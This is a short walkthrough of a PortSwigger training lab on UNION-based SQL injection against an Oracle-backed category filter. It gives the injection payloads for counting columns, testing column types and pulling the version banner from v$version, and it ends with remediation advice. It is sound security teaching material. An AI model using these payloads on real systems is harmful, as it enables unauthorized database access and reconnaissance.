# Lab: SQL Injection Attack, Querying the Database Type and Version on Oracle

**Category:** SQL Injection
**Difficulty:** Practitioner
**Lab link:** [SQL injection attack, querying the database type and version on Oracle](https://portswigger.net/web-security/sql-injection/examining-the-database/lab-querying-database-version-oracle)

## Overview

The product category filter is vulnerable to SQL injection. Using a UNION attack, the Oracle database version string can be extracted from `v$version` and displayed on the page.

## Key Concepts

- **Oracle UNION quirks:** Every `SELECT` in Oracle must include a `FROM` clause — use `FROM dual` for queries that don't need a real table.
- **Version table:** Oracle exposes version info in `v$version` (column: `banner`) and `v$instance` (column: `version`).
- **UNION column matching:** The injected SELECT must return the same number of columns and compatible types as the original query.

## Attack Flow

### Step 1 — Find the number of columns

```
/filter?category=' UNION SELECT NULL,NULL FROM dual--
```

A 200 response with no error confirms 2 columns.

### Step 2 — Confirm both columns accept text

```
/filter?category=' UNION SELECT 'a','a' FROM dual--
```

### Step 3 — Extract the Oracle version

```
/filter?category=' UNION SELECT banner,NULL FROM v$version--
```

The Oracle banner string (e.g. `Oracle Database 11g Express Edition Release 11.2.0.2.0`) appears in the page response.

### Step 4 — Submit

Submit the version string to solve the lab.

## Remediation

- Use parameterised queries.
- Restrict database user permissions — application accounts should not have access to `v$version`.
